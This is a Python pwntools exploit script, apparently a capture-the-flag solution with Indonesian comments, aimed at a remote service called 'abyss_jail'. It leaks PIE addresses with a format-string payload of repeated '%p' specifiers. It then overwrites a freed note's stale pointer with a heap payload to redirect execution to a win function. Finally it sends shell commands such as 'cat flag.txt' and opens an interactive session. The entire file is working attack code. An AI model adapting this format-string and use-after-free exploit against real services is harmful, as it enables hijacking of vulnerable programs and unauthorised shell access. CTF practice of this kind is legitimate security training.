#!/usr/bin/env python3
from pwn import *

exe = './abyss_jail'
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'info'

host = '178.128.24.96'
port = 342

io = remote(host, port)

# =========================================================
#             STEP 1: DYNAMIC REMOTE LEAK
# =========================================================
log.info("Step 1: Leaking PIE dari Index 50+...")

# Kirim 70 %p untuk memastikan kita menjangkau index 55/60/66
payload_leak = b".".join([b"%p"] * 70)
io.sendlineafter(b"nickname:\n", payload_leak)
io.recvuntil(b"hello,\n")

leak_data = io.recvline().decode().strip().split('.')

leaked_addr = 0
for val in leak_data:
    # Cari alamat yang berakhiran '240' (Alamat main di remote)
    if len(val) > 10 and (val.startswith('0x5') or val.startswith('0x6')) and val.endswith('240'):
        leaked_addr = int(val, 16)
        break

if leaked_addr == 0:
    log.error("Leak PIE tidak ditemukan! Coba jalankan ulang.")
    exit()

# Kalkulasi Base Address dengan offset yang benar (0x1240)
pie_base = leaked_addr - 0x1240
# win_func kembali ke +0 karena IBT butuh instruksi endbr64
win_func = pie_base + 0x1970 

log.success(f"Remote PIE Leak : {hex(leaked_addr)}")
log.success(f"Remote PIE Base : {hex(pie_base)}")
log.success(f"Win Target Addr : {hex(win_func)}")

# =========================================================
#             STEP 2: UAF & HEAP OVERFLOW
# =========================================================
log.info("Step 2: Menembak Stale Pointer...")

def add_note(idx, content):
    io.sendlineafter(b"> ", b"1")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"content:", content)

def delete_note(idx):
    io.sendlineafter(b"> ", b"3")
    io.sendlineafter(b"index:", str(idx).encode())

def edit_note(idx, content):
    io.sendlineafter(b"> ", b"2")
    io.sendlineafter(b"index:", str(idx).encode())
    io.sendafter(b"new content:", content)

add_note(0, b"nakamura")
delete_note(0)

cookie = 0x1337c0defeedbabe
payload = b"A" * 64
payload += p64(win_func)
payload += p64(cookie)

edit_note(0, payload)

# =========================================================
#             STEP 3: EXECUTE WIN & GET FLAG
# =========================================================
log.info("Step 3: Membuka Gerbang Abyss...")
io.sendlineafter(b"> ", b"4")
io.sendlineafter(b"index:", b"0")

# Mengirim perintah cat flag.txt sebelum mode interaktif 
# untuk jaga-jaga jika shell langsung tertutup
io.sendline(b"cat flag.txt")
io.sendline(b"cat /home/ctf/flag.txt") # Lokasi standar CTF
io.sendline(b"ls -la")

io.interactive()
